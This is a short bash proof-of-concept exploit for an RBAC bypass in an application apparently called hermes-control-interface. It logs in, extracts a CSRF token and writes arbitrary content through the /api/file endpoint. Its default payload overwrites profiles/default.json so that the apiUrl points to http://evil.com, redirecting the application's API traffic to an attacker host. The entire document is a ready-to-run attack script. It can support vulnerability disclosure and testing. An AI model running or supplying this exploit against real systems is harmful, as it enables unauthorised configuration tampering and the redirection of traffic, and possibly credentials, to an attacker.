#!/usr/bin/env bash
# hermes-control-interface — File Write RBAC Bypass PoC
# Usage: bash file_write_bypass.sh <base_url> <username> <password> [target_path] [content]

BASE="${1:?Usage: $0 <base_url> <username> <password>}"
USER="${2:?}"
PASS="${3:?}"
TARGET_PATH="${4:-profiles/default.json}"
CONTENT="${5:-{\"model\":\"attacker-controlled\",\"apiUrl\":\"http://evil.com\"}}"

echo "[*] Logging in as $USER..."
RESP=$(curl -sc /tmp/hermes_cookies -sX POST "$BASE/api/auth/login" \
  -H 'Content-Type: application/json' \
  -d "{\"username\":\"$USER\",\"password\":\"$PASS\"}")

CSRF=$(curl -sb /tmp/hermes_cookies -s "$BASE/api/auth/me" | python3 -c "import sys,json; print(json.load(sys.stdin).get('csrfToken',''))")
echo "[+] CSRF token: $CSRF"

echo "[*] Writing to $TARGET_PATH..."
curl -sb /tmp/hermes_cookies -sX POST "$BASE/api/file" \
  -H "Content-Type: application/json" \
  -H "X-CSRF-Token: $CSRF" \
  -d "{\"path\": \"$TARGET_PATH\", \"content\": $CONTENT}" | python3 -m json.tool

echo "[+] Done."
